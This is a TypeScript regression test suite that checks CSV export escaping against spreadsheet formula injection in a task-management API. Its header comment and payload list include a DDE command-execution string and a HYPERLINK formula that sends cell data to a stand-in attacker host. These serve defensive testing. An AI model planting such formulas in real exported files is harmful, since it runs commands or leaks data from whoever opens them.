/**
 * Regression suite for the 2026-07-28 security audit (docs/security-audit-2026-07-28.md).
 *
 * Finding M-2 (CSV formula injection): csvEscape handled RFC-4180 quoting but
 * not spreadsheet formula triggers. Task titles, descriptions, list names and
 * tags all reach GET /v1/export?format=csv, and any project collaborator can
 * author them — so a title of `=cmd|'/c calc'!A0` executed, and
 * `=HYPERLINK("https://evil/?d="&A1,"x")` exfiltrated, when the victim opened
 * the download in Excel / Sheets / LibreOffice.
 */
import { describe, expect, inject, it, afterAll, beforeAll } from 'vitest';
import {
  csvEscape,
  neutralizeFormula,
  parseCsv,
  stripFormulaGuard,
  toCsv,
} from '../src/notify/csv';
import { createWorkspaceViaApi, devLogin, startTestServer } from './helpers';
import { createPersonalTaskViaApi } from './notifyHelpers';
import type { RunningServer } from '../src/server';

const dbUrl = inject('dbUrl');

const PAYLOADS = [
  '=1+1',
  '=cmd|\'/c calc\'!A0',
  '+1234567890',
  '-2+3',
  '@SUM(A1:A2)',
  '=HYPERLINK("https://evil.example/?d="&A1,"Click me")',
  '\tleading-tab',
  '\rleading-cr',
];

describe('csvEscape formula neutralization (audit M-2)', () => {
  it.each(PAYLOADS)('prefixes %j so a spreadsheet treats it as text', (payload) => {
    const escaped = csvEscape(payload);
    // The apostrophe must come first — before any RFC-4180 quoting.
    const unquoted = escaped.startsWith('"') ? escaped.slice(1) : escaped;
    expect(unquoted.startsWith("'")).toBe(true);
  });

  it('leaves ordinary values untouched', () => {
    for (const safe of ['Buy milk', 'Q3 report', 'a=b', 'ver 1-2', 'user@example.com']) {
      expect(csvEscape(safe)).toBe(safe);
    }
  });

  it('still quotes commas, quotes and newlines correctly', () => {
    expect(csvEscape('a,b')).toBe('"a,b"');
    expect(csvEscape('say "hi"')).toBe('"say ""hi"""');
    expect(csvEscape('line1\nline2')).toBe('"line1\nline2"');
  });

  it('combines both rules for a dangerous value that also needs quoting', () => {
    expect(csvEscape('=HYPERLINK("x","y")')).toBe('"\'=HYPERLINK(""x"",""y"")"');
  });

  it('round-trips losslessly through neutralize -> strip', () => {
    for (const p of [...PAYLOADS, 'Buy milk', "'already quoted", '']) {
      expect(stripFormulaGuard(neutralizeFormula(p))).toBe(p);
    }
  });

  it('does not strip an apostrophe that is part of real content', () => {
    expect(stripFormulaGuard("'tis the season")).toBe("'tis the season");
    expect(stripFormulaGuard("O'Brien")).toBe("O'Brien");
  });

  it('emits a header row that is itself neutralized', () => {
    const csv = toCsv(['=evil'], [['=payload']]);
    expect(csv.startsWith("'=evil")).toBe(true);
    expect(parseCsv(csv)[1]?.[0]).toBe("'=payload");
  });
});

describe.skipIf(!dbUrl)('CSV export escaping end to end (audit M-2)', () => {
  let server: RunningServer;
  let base: string;
  let token: string;
  let ws: string;

  beforeAll(async () => {
    server = await startTestServer(dbUrl);
    base = server.url;
    token = await devLogin(base, 'csvinj@flowtick.dev', 'CSV Inj');
    ws = await createWorkspaceViaApi(base, token, 'csv inj ws');
  });

  afterAll(async () => {
    await server?.close();
  });

  it('neutralizes a malicious task title in the exported file', async () => {
    await createPersonalTaskViaApi(base, { token, id: '', email: '' }, ws, {
      title: '=HYPERLINK("https://evil.example/?d="&A1,"Click")',
    });

    const res = await fetch(`${base}/v1/export?format=csv`, {
      headers: { authorization: `Bearer ${token}`, 'x-workspace-id': ws },
    });
    expect(res.status).toBe(200);
    const body = await res.text();

    expect(body).toContain('=HYPERLINK'); // content preserved
    // ...but never at the start of a cell, which is what makes it a formula
    for (const line of body.split('\r\n').filter(Boolean)) {
      for (const cell of parseCsv(line)[0] ?? []) {
        expect(cell.startsWith('=')).toBe(false);
        expect(cell.startsWith('@')).toBe(false);
      }
    }
  });
});
